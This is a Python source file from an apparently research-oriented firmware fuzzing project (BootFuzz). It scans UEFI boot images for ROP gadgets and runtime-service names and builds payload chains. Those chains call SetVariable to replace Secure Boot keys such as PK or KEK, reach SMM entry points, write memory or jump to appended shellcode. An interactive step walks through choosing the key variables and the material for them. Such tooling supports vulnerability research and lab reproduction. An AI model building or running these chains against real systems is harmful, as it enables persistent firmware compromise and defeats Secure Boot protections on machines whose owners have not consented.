#!/usr/bin/env python3
"""
build_rop_payload.py

Higher-level ROP payload builder for BootFuzz.

Calls the gadget search (generate_rop.py logic), scans the boot image for
interesting UEFI / boot functions, and emits a final byte buffer that can be
handed to generate_exploit.py.

What you can achieve once you have control of the instruction pointer depends
on the functions and gadgets present in the image:

  setvariable   – call Runtime Services SetVariable (persist boot entry, clear PK)
  call          – call an arbitrary address you supply (or one found in the image)
  write_mem     – write a value to an address (needs pop + mov/store gadgets)
  shellcode     – pivot or jump to appended shellcode
  list          – only report gadgets and interesting functions; do not build

The tool never claims a working exploit. It produces a best-effort chain from
the gadgets it can see and documents the gaps.
"""

from __future__ import annotations

import argparse
import re
import struct
import subprocess
import sys
from pathlib import Path

_REPO_ROOT = Path(__file__).resolve().parents[1]
if str(_REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(_REPO_ROOT))
_SCRIPTS_DIR = Path(__file__).resolve().parent
if str(_SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(_SCRIPTS_DIR))

from bootfuzz.arch import ARCH_SPECS, get_arch_spec, make_nop_sled  # noqa: E402
from bootfuzz.byte_reader import ByteReader  # noqa: E402
from bootfuzz.constants import (  # noqa: E402
    DEFAULT_SMM_COMM_BUFFER_SIZE,
    EFI_GLOBAL_VARIABLE_GUID,
    EFI_IMAGE_SECURITY_DATABASE_GUID,
)

PLACEHOLDER_WORD = 0x41414141
DEFAULT_VAR_ATTRS = 0x00000007

# ---------------------------------------------------------------------------
# Interesting function names commonly useful after a boot-image control-flow
# hijack. The scanner looks for these as ASCII / UTF-16LE strings.
# ---------------------------------------------------------------------------
INTERESTING = [
    "SetVariable",
    "GetVariable",
    "AllocatePool",
    "FreePool",
    "CopyMem",
    "SetMem",
    "LocateProtocol",
    "HandleProtocol",
    "InstallProtocolInterface",
    "SmmCommunicate",
    "ExitBootServices",
    "LoadImage",
    "StartImage",
    "ConnectController",
    "RaiseTPL",
    "RestoreTPL",
]

ARCH_PTR = {name: spec.ptr_size for name, spec in ARCH_SPECS.items()}


def find_interesting_functions(data: bytes) -> list[tuple[str, int]]:
    """Return (name, file_offset) for every interesting string found."""
    hits = []
    for name in INTERESTING:
        # ASCII
        idx = 0
        raw = name.encode("ascii")
        while True:
            pos = data.find(raw, idx)
            if pos == -1:
                break
            hits.append((name, pos))
            idx = pos + 1
        # UTF-16LE (common in UEFI)
        raw16 = name.encode("utf-16le")
        idx = 0
        while True:
            pos = data.find(raw16, idx)
            if pos == -1:
                break
            hits.append((name + " (utf16)", pos))
            idx = pos + 1
    # de-duplicate keeping first occurrence of each plain name
    seen = set()
    unique = []
    for name, off in hits:
        key = name.split()[0]
        if key not in seen:
            seen.add(key)
            unique.append((name, off))
    return unique


def find_simple_gadgets(data: bytes, arch: str, limit: int = 30) -> list[tuple[int, str]]:
    """Thin wrapper around the architecture-aware Capstone scan in generate_rop.py."""
    try:
        from generate_rop import find_gadgets_capstone
        return find_gadgets_capstone(data, arch, limit)
    except (ImportError, RuntimeError, ValueError):
        return []


def pick_pop_ret(gadgets: list[tuple[int, str]], arch: str = "x86_64") -> tuple[int, str] | None:
    """Prefer a register-loading + return sequence for `arch` when one is present."""
    spec = get_arch_spec(arch) if arch in ARCH_SPECS else None
    pop_tokens = spec.pop_like_mnemonics if spec else ("pop",)
    ret_tokens = spec.ret_mnemonics if spec else ("ret",)
    for off, text in gadgets:
        low = text.lower()
        if any(p in low for p in pop_tokens) and any(r in low for r in ret_tokens):
            return off, text
    for off, text in gadgets:
        low = text.lower()
        if any(r in low for r in ret_tokens):
            return off, text
    return gadgets[0] if gadgets else None


def build_chain(
    goal: str,
    gadgets: list[tuple[int, str]],
    functions: list[tuple[str, int]],
    arch: str,
    call_target: int | None,
    write_addr: int | None,
    write_value: int | None,
    shellcode: bytes,
    base_addr: int = 0,
) -> tuple[bytes, str]:
    """
    Build a best-effort chain. Returns (bytes, human-readable explanation).
    """
    spec = get_arch_spec(arch) if arch in ARCH_SPECS else None
    ptr = spec.ptr_size if spec else 8
    endian = spec.endian if spec else "<"

    def pack(v: int) -> bytes:
        return struct.pack(endian + ("Q" if ptr == 8 else "I"), v & ((1 << (ptr * 8)) - 1))

    pop = pick_pop_ret(gadgets, arch=arch)
    explanation = []

    if goal == "list":
        return b"", "list-only mode; no chain emitted"

    if not pop:
        explanation.append("No usable gadget found; emitting an architecture-native NOP placeholder.")
        nop_count = 16 if (spec and spec.insn_align == 1) else 4
        nop_pad = make_nop_sled(arch, nop_count) if spec else (b"\x90" * 16)
        return nop_pad + pack(PLACEHOLDER_WORD), "\n".join(explanation)

    pop_off, pop_text = pop
    pop_addr = base_addr + pop_off
    addr_kind = f"virtual address 0x{pop_addr:x} (base 0x{base_addr:x} + 0x{pop_off:x})" if base_addr else f"file offset 0x{pop_off:x}"
    explanation.append(f"Using gadget at {addr_kind}: {pop_text}")

    chain: list[int] = []

    if goal == "setvariable":
        sv = next((off for name, off in functions if name.startswith("SetVariable")), None)
        target = call_target if call_target is not None else ((base_addr + sv) if sv is not None else 0x0)
        explanation.append(
            "Goal: call SetVariable. "
            "String hit is only a name reference; replace the target with the real "
            "Runtime Services function pointer once you have it from the image."
        )
        chain = [pop_addr, 0x0, 0x0, 0x0, target]

    elif goal == "call":
        target = call_target if call_target is not None else 0x0
        explanation.append(f"Goal: call user-supplied target 0x{target:x}")
        chain = [pop_addr, target]

    elif goal == "write_mem":
        addr = write_addr if write_addr is not None else 0x0
        val = write_value if write_value is not None else PLACEHOLDER_WORD
        explanation.append(f"Goal: write 0x{val:x} to 0x{addr:x} (needs a store gadget; using pop as stand-in)")
        chain = [pop_addr, addr, val]

    elif goal == "shellcode":
        explanation.append("Goal: jump to appended shellcode (user must ensure the landing address is executable)")
        chain = [pop_addr]
        payload = b"".join(pack(c) for c in chain) + shellcode
        return payload, "\n".join(explanation)

    elif goal == "smm":
        explanation.append("Goal: SmmCommunicate-style call (placeholder). Supply the real entry and buffer.")
        chain = [pop_addr, DEFAULT_SMM_COMM_BUFFER_SIZE]

    else:
        explanation.append(f"Unknown goal {goal}; emitting raw gadget address")
        chain = [pop_addr]

    payload = b"".join(pack(c) for c in chain)
    if shellcode and goal != "shellcode":
        payload += shellcode
        explanation.append(f"Appended {len(shellcode)} bytes of user shellcode")
    return payload, "\n".join(explanation)



# ---------------------------------------------------------------------------
# Interactive selection helpers
# ---------------------------------------------------------------------------

COMMON_VARIABLES = [
    ("PK",           "Platform Key (Secure Boot root)"),
    ("KEK",          "Key Exchange Key"),
    ("db",           "Authorized signature database"),
    ("dbx",          "Forbidden signature database"),
    ("BootOrder",    "Boot order list"),
    ("Boot0000",     "First boot entry"),
    ("SecureBoot",   "Secure Boot enable flag"),
    ("SetupMode",    "Setup mode flag"),
    ("Custom",       "Type your own variable name"),
]

COMMON_GUIDS = [
    (EFI_GLOBAL_VARIABLE_GUID.upper(), "EFI Global Variable"),
    (EFI_IMAGE_SECURITY_DATABASE_GUID.upper(), "EFI Image Security Database"),
    ("Custom", "Type a GUID"),
]

COMMON_ATTRS = [
    (0x00000007, "NV | BS | RT (non-volatile, boot+runtime)"),
    (0x00000006, "BS | RT"),
    (0x00000003, "NV | BS"),
    (0x00000001, "NV only"),
]

SMM_OPTIONS = [
    ("SmmCommunicate", "Call SmmCommunicate (needs communicate buffer)"),
    ("Custom", "Supply your own SMM entry address"),
]


def _prompt_choice(title: str, options: list[tuple], allow_custom_text: bool = False) -> str | int | None:
    """Print a numbered list and return the chosen value (or None on EOF/empty)."""
    print(f"\n{title}")
    for i, item in enumerate(options, 1):
        label = item[0] if isinstance(item, tuple) else item
        desc = item[1] if isinstance(item, tuple) and len(item) > 1 else ""
        extra = f"  - {desc}" if desc else ""
        print(f"  {i}. {label}{extra}")
    try:
        raw = input("Select number (or Enter to skip): ").strip()
    except EOFError:
        return None
    if not raw:
        return None
    try:
        idx = int(raw) - 1
        if 0 <= idx < len(options):
            chosen = options[idx]
            val = chosen[0] if isinstance(chosen, tuple) else chosen
            if val == "Custom" and allow_custom_text:
                custom = input("Enter custom value: ").strip()
                return custom or None
            return val
    except ValueError:
        pass
    print("Invalid selection")
    return None


def interactive_setvariable() -> dict:
    """Ask the user which variable to set and collect key material."""
    name = _prompt_choice("UEFI variable to set:", COMMON_VARIABLES, allow_custom_text=True) or "PK"

    # Suggest the usual GUID for this variable
    suggested = {
        "PK": COMMON_GUIDS[0],
        "KEK": COMMON_GUIDS[0],
        "db": COMMON_GUIDS[1],
        "dbx": COMMON_GUIDS[1],
    }.get(name, COMMON_GUIDS[0])
    print(f"\nSuggested GUID for {name}: {suggested[0]} ({suggested[1]})")
    guid = _prompt_choice("Vendor GUID (suggested is pre-selected as 1 if you just press Enter later):",
                          COMMON_GUIDS, allow_custom_text=True) or suggested[0]

    print("\nAttributes control where the variable lives and who can read it.")
    print("  Most Secure Boot keys use NV|BS|RT (non-volatile, visible at boot and runtime).")
    attr = _prompt_choice("Attributes:", [(hex(a), d) for a, d in COMMON_ATTRS])
    attributes = int(attr, 16) if isinstance(attr, str) and attr.startswith("0x") else DEFAULT_VAR_ATTRS

    # Key / cert material
    print(f"\nMaterial for {name}:")
    print("  1. I already have a key/cert/.db file")
    print("  2. Use the built-in AMI test Platform Key (PK only)")
    print("  3. Generate a placeholder test blob for me")
    print("  4. Skip (no file)")
    try:
        choice = input("Select (1-4): ").strip()
    except EOFError:
        choice = "4"

    key_file = None
    if choice == "1":
        path = input("Path to your key/cert/.db file: ").strip()
        if path and Path(path).is_file():
            key_file = path
        else:
            print("[!] File not found, continuing without it")
    elif choice == "2" and name == "PK":
        key_file = "USE_AMI_TEST_PK"
    elif choice == "3":
        key_file = "GENERATE_PLACEHOLDER"

    return {
        "var_name": name,
        "guid": guid,
        "attributes": attributes,
        "data": "",
        "key_file": key_file,
    }


def interactive_smm() -> dict:
    """Ask which SMM path to attempt."""
    choice = _prompt_choice("SMM target:", SMM_OPTIONS, allow_custom_text=True)
    try:
        size = input(f"Communicate buffer size (decimal, Enter for {DEFAULT_SMM_COMM_BUFFER_SIZE:#x}): ").strip()
    except EOFError:
        size = ""
    return {
        "smm_target": choice or "SmmCommunicate",
        "buffer_size": int(size) if size.isdigit() else DEFAULT_SMM_COMM_BUFFER_SIZE,
    }


def interactive_call(functions: list[tuple[str, int]]) -> int | None:
    """List discovered functions and let the user pick one by number."""
    if not functions:
        print("No interesting functions found in the image.")
        return None
    print("\nInteresting functions found:")
    for i, (name, off) in enumerate(functions, 1):
        print(f"  {i}. {name}  @ file offset 0x{off:08x}")
    try:
        raw = input("Select number to use as call target (Enter to skip): ").strip()
    except EOFError:
        return None
    if not raw:
        return None
    try:
        idx = int(raw) - 1
        if 0 <= idx < len(functions):
            name, off = functions[idx]
            print(f"[!] Using file offset 0x{off:x} of '{name}' as placeholder.")
            print("    This is NOT the real function address; replace it after you resolve the pointer.")
            return off
    except ValueError:
        pass
    print("Invalid selection")
    return None


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Build a final ROP payload from gadgets and interesting functions in a boot image"
    )
    parser.add_argument("module", type=Path, help="Boot image or extracted module")
    parser.add_argument("--arch", choices=sorted(ARCH_SPECS.keys()), default="x86_64",
                        help="Target architecture (default: x86_64)")
    parser.add_argument(
        "--goal",
        choices=["setvariable", "call", "write_mem", "shellcode", "smm", "list"],
        default="list",
        help="What the chain should try to achieve",
    )
    parser.add_argument("--interactive", action="store_true",
                        help="Prompt for variable / function / SMM choices")
    parser.add_argument("--call-target", type=lambda x: int(x, 0), default=None,
                        help="Address to call (for --goal call or to override setvariable)")
    parser.add_argument("--write-addr", type=lambda x: int(x, 0), default=None)
    parser.add_argument("--write-value", type=lambda x: int(x, 0), default=None)
    parser.add_argument("--shellcode", type=Path, help="Optional shellcode file to append")
    parser.add_argument("--base", type=lambda x: int(x, 0), default=0,
                        help="Optional virtual load base address added to file offsets (default: 0)")
    parser.add_argument("-o", "--output", type=Path, default=Path("./rop_payload"))
    parser.add_argument("--limit", type=int, default=20, help="Max gadgets to consider")
    args = parser.parse_args()

    if not args.module.is_file():
        print(f"error: module not found: {args.module}", file=sys.stderr)
        return 1
    if args.limit < 0 or args.base < 0:
        print("error: --limit and --base must be >= 0", file=sys.stderr)
        return 1

    args.output.mkdir(parents=True, exist_ok=True)
    with ByteReader.open_file(args.module) as reader:
        data = reader.slice(0, len(reader))

    # 1. Interesting functions
    functions = find_interesting_functions(data)
    fn_report = args.output / "interesting_functions.txt"
    lines = [f"{name} @ file offset 0x{off:08x}" for name, off in functions]
    fn_report.write_text("\n".join(lines) + ("\n" if lines else "(none found)\n"), encoding="utf-8")
    print(f"[+] {len(functions)} interesting function name(s) -> {fn_report}")

    # 2. Gadgets (single in-process pass via generate_rop.write_rop_report)
    gadgets = find_simple_gadgets(data, args.arch, args.limit)
    rop_dir = args.output / "rop"
    try:
        from generate_rop import write_rop_report
        write_rop_report(
            args.module, args.arch, rop_dir, limit=args.limit, data=data, gadgets=gadgets
        )
    except (ImportError, OSError, RuntimeError):
        rop_dir.mkdir(exist_ok=True)
    print(f"[+] {len(gadgets)} gadget candidate(s) from Capstone scan")

    # 3. Build
    # Interactive selection (only when requested)
    extra_info = ""
    if args.interactive:
        if args.goal == "setvariable":
            info = interactive_setvariable()
            key_note = ""
            kf = info.get("key_file")
            safe_var = re.sub(r"[^A-Za-z0-9_-]", "_", info["var_name"]) or "var"
            if kf == "GENERATE_PLACEHOLDER" or kf == "USE_AMI_TEST_PK":
                tool = Path(__file__).parent / "uefi_key_tool.py"
                out_key = args.output / f"{safe_var}_material.bin"
                cmd = [sys.executable, str(tool), "--var", info["var_name"] if info["var_name"] in ("PK", "KEK", "db", "dbx") else "custom", "-o", str(out_key)]
                if kf == "USE_AMI_TEST_PK":
                    cmd.append("--use-ami-test-pk")
                else:
                    cmd.append("--placeholder")
                subprocess.run(cmd, check=False)
                if out_key.is_file():
                    key_note = f"Key material: {out_key}\n"
                    print(f"[+] Key material written to {out_key}")
            elif kf and Path(kf).is_file():
                tool = Path(__file__).parent / "uefi_key_tool.py"
                out_key = args.output / f"{safe_var}_material.bin"
                subprocess.run(
                    [sys.executable, str(tool), "--var", info["var_name"] if info["var_name"] in ("PK", "KEK", "db", "dbx") else "custom",
                     "--input", kf, "-o", str(out_key)],
                    check=False,
                )
                if out_key.is_file():
                    key_note = f"Key material (wrapped): {out_key}\n"
                    print(f"[+] Wrapped key material -> {out_key}")
            extra_info = (
                f"Variable: {info['var_name']}\n"
                f"GUID: {info['guid']}\n"
                f"Attributes: 0x{info['attributes']:x}\n"
                f"{key_note}"
            )
            print(f"[+] Selected variable: {info['var_name']}")
        elif args.goal == "smm":
            info = interactive_smm()
            extra_info = f"SMM target: {info['smm_target']}\nBuffer size: {info['buffer_size']}\n"
            print(f"[+] Selected SMM target: {info['smm_target']}")
        elif args.goal == "call":
            chosen = interactive_call(functions)
            if chosen is not None and args.call_target is None:
                args.call_target = chosen

    if args.shellcode is not None and not args.shellcode.is_file():
        print(f"error: shellcode file not found: {args.shellcode}", file=sys.stderr)
        return 1
    shellcode = args.shellcode.read_bytes() if args.shellcode else b""
    payload, explanation = build_chain(
        args.goal, gadgets, functions, args.arch,
        args.call_target, args.write_addr, args.write_value, shellcode,
        base_addr=args.base,
    )

    if args.goal != "list":
        out_bin = args.output / "final_payload.bin"
        out_bin.write_bytes(payload)
        print(f"[+] Final payload ({len(payload)} bytes) -> {out_bin}")

    (args.output / "README_ROP_PAYLOAD.txt").write_text(
        f"Goal: {args.goal}\nArchitecture: {args.arch}\nModule: {args.module.name}\n\n"
        f"{extra_info}"
        f"{explanation}\n\n"
        "Next step:\n"
        "  python3 scripts/generate_exploit.py final_payload.bin --type generic -o ./lab\n"
        f"  ./scripts/prepare_qemu_repro.sh -a {args.arch} -o ./qemu <original_image> ./lab/payload.bin\n",
        encoding="utf-8",
    )
    print(f"[+] Explanation -> {args.output / 'README_ROP_PAYLOAD.txt'}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
